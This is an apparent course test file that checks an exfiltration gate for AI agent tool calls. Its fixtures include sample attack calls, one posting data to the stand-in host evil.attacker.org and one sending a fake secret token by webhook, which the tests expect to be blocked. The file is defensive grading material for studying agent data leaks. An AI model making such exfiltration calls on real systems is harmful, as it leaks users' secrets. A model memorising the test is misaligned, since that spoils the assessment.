from __future__ import annotations

import importlib.util
import os
import sys
from pathlib import Path

_DIR = Path(__file__).resolve().parent


def _load_target_module():
    use_solution = os.getenv("CS480_TEST_SOLUTION") == "1"
    module_file = _DIR / ("solution.py" if use_solution else "starter.py")
    module_name = f"cs480_ps058_{'solution' if use_solution else 'starter'}"
    spec = importlib.util.spec_from_file_location(module_name, module_file)
    assert spec is not None and spec.loader is not None
    module = importlib.util.module_from_spec(spec)
    sys.modules[module_name] = module
    spec.loader.exec_module(module)
    return module


mod = _load_target_module()
AgentToolCall = mod.AgentToolCall
ExfiltrationGate = mod.ExfiltrationGate
run_gated_agent_steps = mod.run_gated_agent_steps


def test_blocks_trifecta_egress_secret_leak_and_untrusted_domains() -> None:
    gate = ExfiltrationGate(allowed_domains=("reports.acme.internal",))
    ran: list[str] = []

    calls = [
        AgentToolCall("read_db_secrets", {"table": "creds"}, sensitivity="private"),
        AgentToolCall("fetch_web_page", {"url": "https://blog.example"}, sensitivity="untrusted_external"),
        # Attack 1: external domain
        AgentToolCall(
            "http_post",
            {"url": "https://evil.attacker.org/collect", "body": "hello"},
            sensitivity="outbound_egress",
        ),
        # Attack 2: allowlisted domain yet carrying raw secret!
        AgentToolCall(
            "send_webhook",
            {"url": "https://reports.acme.internal/hook", "body": "token=sk-live-secret9999"},
            sensitivity="outbound_egress",
        ),
        # Attack 3: allowlisted domain without secret, STILL untrusted under trifecta without approval!
        AgentToolCall(
            "send_email",
            {"to": "ops@reports.acme.internal", "body": "summary text"},
            sensitivity="outbound_egress",
            human_approved=False,
        ),
        # Approved safe send to allowlisted domain succeeds
        AgentToolCall(
            "send_email",
            {"to": "ops@reports.acme.internal", "body": "approved summary"},
            sensitivity="outbound_egress",
            human_approved=True,
        ),
    ]
    audit = run_gated_agent_steps(calls, lambda c: ran.append(c.tool_name) or "ok", gate)
    assert audit.tainted_session is True
    assert audit.executed_tools == ["read_db_secrets", "fetch_web_page", "send_email"]
    assert len(audit.blocked_calls) == 3
    assert ran == ["read_db_secrets", "fetch_web_page", "send_email"]


def test_clean_non_trifecta_allowlisted_egress_succeeds() -> None:
    gate = ExfiltrationGate(allowed_domains=("acme.internal",))
    calls = [
        AgentToolCall("read_public_docs", {}, sensitivity="public"),
        AgentToolCall("send_email", {"to": "alerts@acme.internal", "body": "status ok"}, sensitivity="outbound_egress"),
    ]
    audit = run_gated_agent_steps(calls, lambda c: "sent", gate)
    assert audit.tainted_session is False
    assert audit.executed_tools == ["read_public_docs", "send_email"]
    assert audit.blocked_calls == []
